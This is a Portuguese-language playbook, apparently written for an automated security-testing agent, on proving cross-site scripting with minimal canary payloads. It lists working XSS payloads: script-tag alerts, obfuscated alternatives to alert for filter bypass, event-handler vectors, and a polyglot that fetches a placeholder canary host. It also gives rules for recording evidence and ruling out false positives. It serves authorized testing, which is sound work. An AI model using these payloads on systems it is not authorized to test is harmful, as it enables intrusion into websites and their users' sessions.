---
title: XSS — Payloads de execução e provas mínimas
tags: [xss, payload, execucao, alert, eventos, polyglot, prova]
upstream: xss-skills-material/Payloads Alternativos para testar por XSS.md, xss-skills-material/XSS.md
---

# XSS — payloads de execução e provas mínimas

> Objetivo: provar execução com o **menor payload possível** e um canário único.
> `alert(1)` é ruído (aparece em exemplos do próprio site). Use um número seu.

## Quando usar

- A reflexão já está confirmada e o contexto é conhecido
  (`xss-deteccao-e-contexto`).
- Você precisa de uma variante quando `<script>`, `alert` ou `onerror` estão
  filtrados.

## 1. Prova com canário

```
<script>alert(93471)</script>
```

Regras:

- O número do canário deve ser o mesmo que você usou na detecção.
- Confirme que `<script>alert(93471)` aparece **literalmente** na resposta
  (sem `&lt;`).
- `alert` pode estar filtrado; troque a função, não o canário.

## 2. Alternativas a `alert` (quando filtrado)

| Função | Payload | Observação |
|---|---|---|
| `print()` | `<script>print()</script>` | quase nunca bloqueado, visual |
| `prompt()` | `<script>prompt(93471)</script>` | mostra valor, útil para exfil manual |
| `confirm()` | `<script>confirm(93471)</script>` | dois botões, óbvio |
| `console.log` | `<script>console.log(93471)</script>` | discreto, sem pop-up |
| `document.title` | `<script>document.title=93471</script>` | visível na aba, sem diálogo |
| indireto | `<script>window['alert'](93471)</script>` | contorna filtro da palavra `alert` |
| indireto | `<script>top['alert'](93471)</script>` | idem |
| vírgula | `<script>(1,alert)(93471)</script>` | evita `alert(` |
| template | `<script>alert\`93471\`</script>` | evita parênteses |

Use `window.origin` / `document.domain` como argumento quando quiser provar
**em qual origem** o código roda (especialmente em iframes/sandbox):

```
<script>alert(window.origin)</script>
<script>prompt(document.domain)</script>
```

## 3. Prova sem JavaScript (confirmar injeção)

Quando `<script>` está bloqueado mas HTML passa, prove a injeção sem JS:

```html
<plaintext>                       <!-- interrompe o parse do resto -->
<marquee>93471</marquee>          <!-- texto rolando = tag aceita -->
<h1>93471</h1>                    <!-- formatação aplicada -->
<u>93471</u>
```

Se o layout muda, a tag foi aceita — é injeção de HTML, não necessariamente XSS.
Não registre como XSS sem um vetor de execução.

## 4. Payloads por evento (bypass de `<script>`)

```html
<img src=x onerror=alert(93471)>
<svg onload=alert(93471)>
<input autofocus onfocus=alert(93471)>
<details open ontoggle=alert(93471)>
<body onpageshow=alert(93471)>
<marquee onstart=alert(93471)>
```

Escolha o evento pelo contexto e pelo que o filtro permite; a lista completa de
substituições está em `xss-bypass-tags-e-filtros`.

## 5. Polyglot (contexto desconhecido)

Quando você não sabe se está em texto, atributo ou string JS, um polyglot
aumenta a chance de quebrar o contexto em uma única tentativa:

```html
javascript:/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><svg onload=fetch(`https://CANARY_HOST/93471`)>
```

Para automação/Blind, uma forma que fecha vários contextos:

```
';"/></textarea></script>
```

Use com moderação: polyglot é para **não perder tempo** em contexto
desconhecido, não substituto do mapa de contexto.

## 6. Prova de execução vs. prova de reflexão

| Situação | Como registrar |
|---|---|
| Reflexão crua + payload correto para o contexto | `confidence: high`; execução citada como esperada |
| Reflexão crua, mas contexto depende de JS que você não executou | `confidence: medium` + limitação explícita |
| Só HTML injection (sem vetor de script) | achado separado (`html-injection`), não XSS |
| Nenhum vetor, só texto escapado | não é achado |

## Evidência mínima (`record_finding`)

- `evidence`: requisição com payload + trecho literal da resposta com
  `<script>alert(93471)` ou o handler cru.
- `control_evidence`: mesma entrada sem tag, para provar que a diferença é a
  injeção.
- `reproduction`: URL/curl exato, incluindo encoding usado.
- `impact`: o que a execução permitiria (cookie, CSRF, defacement) — sem
  exagerar.

## Cobertura (`record_coverage`)

- `execucao` — qual payload/evento funcionou (ou `safe` se todos filtrados).
- `alternativa-alert` — usou `print`/`prompt`/`console`?
- `polyglot` — necessário?

## Falsos positivos e kill signals

- Payload refletido **dentro** de `<script>` existente mas com `</script>`
  escapado e sem forma de sair da string → não executa.
- `onerror` refletido em atributo que o navegador não trata como handler
  (ex.: dentro de `data-*` textual).
- Payload aparece em resposta de API JSON, não renderizada como HTML.
- `alert` bloqueado por CSP (script não roda) — é problema de CSP, não de
  reflexão: veja `xss-csp-bypass`.

## Orçamento e parada

- Uma prova boa por contexto; não repita o mesmo payload em 20 parâmetros.
- Se 3 variações falharem, o problema é encoding/contexto → volte ao mapa.
- Encerre o vetor quando tiver prova ou quando a matriz de testes estiver
  coberta como `safe`.
